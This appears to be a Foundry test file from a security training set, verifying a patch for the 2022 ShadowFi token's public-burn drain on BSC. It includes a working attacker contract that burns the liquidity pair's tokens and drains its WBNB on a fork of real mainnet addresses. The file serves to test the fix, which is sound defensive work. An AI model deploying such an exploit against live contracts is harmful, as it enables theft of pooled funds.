// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ShadowFi (SDF) public-burn drain (BSC, Sept 2022).
//
// The fix (patch/fix.diff): `burn(address account, uint256 _amount)` starts with
// `require(account == msg.sender, "Can only burn your own tokens.")`, so a caller can only
// burn its own SDF. The patched runtime in patch/runtime/<address>.hex is
// patch/src/ShadowFi.sol compiled with the on-chain settings (solc 0.8.4, optimizer 200 runs)
// by crypto-training's scripts/build-poc-patch.mjs: the same code the EVM Playground runs in
// "Patched" mode, etched over SDF at the PoC's fork block.
//
// Run: _shared/run_poc.sh 2022-09-Shadowfi_exp -vv

interface IShadowFiPatchTest {
    function burn(address account, uint256 amount) external;
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IWBNBPatchTest {
    function deposit() external payable;
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IPairPatchTest {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterPatchTest {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IWBNBPatchTest constant WBNB = IWBNBPatchTest(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouterPatchTest constant ROUTER = IRouterPatchTest(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IShadowFiPatchTest constant SDF = IShadowFiPatchTest(0x10bc28d2810dD462E16facfF18f78783e859351b);
IPairPatchTest constant PAIR = IPairPatchTest(0xF9e3151e813cd6729D52d9A0C3ee69F22CcE650A);
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The attack from test/Shadowfi_exp.sol (testExploit), split into its three steps so the
/// patched test can expect the revert on the burn alone.
contract ShadowfiAttacker {
    function buyDust() external payable {
        WBNB.deposit{value: msg.value}();
        WBNB.approve(address(ROUTER), type(uint256).max);
        _swap(address(WBNB), address(SDF), WBNB.balanceOf(address(this)));
        SDF.approve(address(ROUTER), type(uint256).max);
    }

    function burnPair() external {
        SDF.burn(address(PAIR), SDF.balanceOf(address(PAIR)) - 1);
    }

    function syncAndSell() external {
        PAIR.sync();
        _swap(address(SDF), address(WBNB), SDF.balanceOf(address(this)));
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}

contract ShadowfiPatchTest is Test {
    uint256 constant SEED = 0.01 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x10bc28d2810dd462e16facff18f78783e859351b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 20_969_095); // same fork as test/Shadowfi_exp.sol
        vm.label(address(SDF), "SDF");
        vm.label(address(PAIR), "SDF/WBNB pair");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(address(SDF), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (ShadowfiAttacker attacker) {
        attacker = new ShadowfiAttacker();
        vm.deal(address(this), SEED);
        attacker.buyDust{value: SEED}();
    }

    // -------------------------------------------------------------------------------------
    // Control: on the original SDF anyone can burn the pair's SDF and drain its WBNB.
    function test_vulnerable_burnDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        ShadowfiAttacker attacker = _newAttacker();
        attacker.burnPair();
        attacker.syncAndSell();

        uint256 gained = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB after", gained, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertGt(gained, 1078 ether, "the attacker drains the pair's WBNB");
        assertLt(WBNB.balanceOf(address(PAIR)), 1e12, "the pair is left with dust WBNB (< 0.000001)");
    }

    // -------------------------------------------------------------------------------------
    // Patched: burn(pair, ...) reverts, the pool keeps its reserves, the sell pays out dust.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(keccak256(address(SDF).code), keccak256(vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)))));
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));

        ShadowfiAttacker attacker = _newAttacker();
        uint256 pairSdfAfterBuy = SDF.balanceOf(address(PAIR));
        uint256 deadBefore = SDF.balanceOf(DEAD);

        vm.expectRevert(bytes("Can only burn your own tokens."));
        attacker.burnPair();
        assertEq(SDF.balanceOf(address(PAIR)), pairSdfAfterBuy, "the pair's SDF is not burned");
        assertEq(SDF.balanceOf(DEAD), deadBefore, "nothing reaches DEAD");

        attacker.syncAndSell(); // the rest of the script still runs: sync + sell the dust SDF
        (uint112 r0,,) = PAIR.getReserves();
        uint256 gained = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: pair SDF reserve after sync", r0, 9);
        emit log_named_decimal_uint("patched: attacker WBNB after (paid 0.01)", gained, 18);
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertGt(uint256(r0), 10_000_000e9, "the SDF reserve stays above 10M SDF");
        assertLt(gained, SEED, "the attacker gets back less than it paid");
        assertGe(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "the pool keeps all of its WBNB");
    }

    /// Holders can still burn their own SDF, but not someone else's.
    function test_patched_holderBurnsOwnTokensOnly() public {
        _applyPatch();
        address holder = makeAddr("holder");
        vm.deal(holder, 1 ether);
        vm.startPrank(holder);
        WBNB.deposit{value: 1 ether}();
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SDF);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, holder, block.timestamp);
        vm.stopPrank();

        uint256 held = SDF.balanceOf(holder);
        assertGt(held, 0, "holder bought SDF");

        // A stranger cannot burn the holder's SDF.
        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("Can only burn your own tokens."));
        SDF.burn(holder, held);
        assertEq(SDF.balanceOf(holder), held);

        // The holder can burn its own SDF; it goes to DEAD as before.
        uint256 deadBefore = SDF.balanceOf(DEAD);
        uint256 amount = held / 2;
        vm.prank(holder);
        SDF.burn(holder, amount);
        emit log_named_decimal_uint("patched: holder SDF before burn", held, 9);
        emit log_named_decimal_uint("patched: holder SDF after burning half", SDF.balanceOf(holder), 9);
        assertEq(SDF.balanceOf(holder), held - amount, "holder burned half");
        assertEq(SDF.balanceOf(DEAD), deadBefore + amount, "burned SDF sits at DEAD");
    }
}
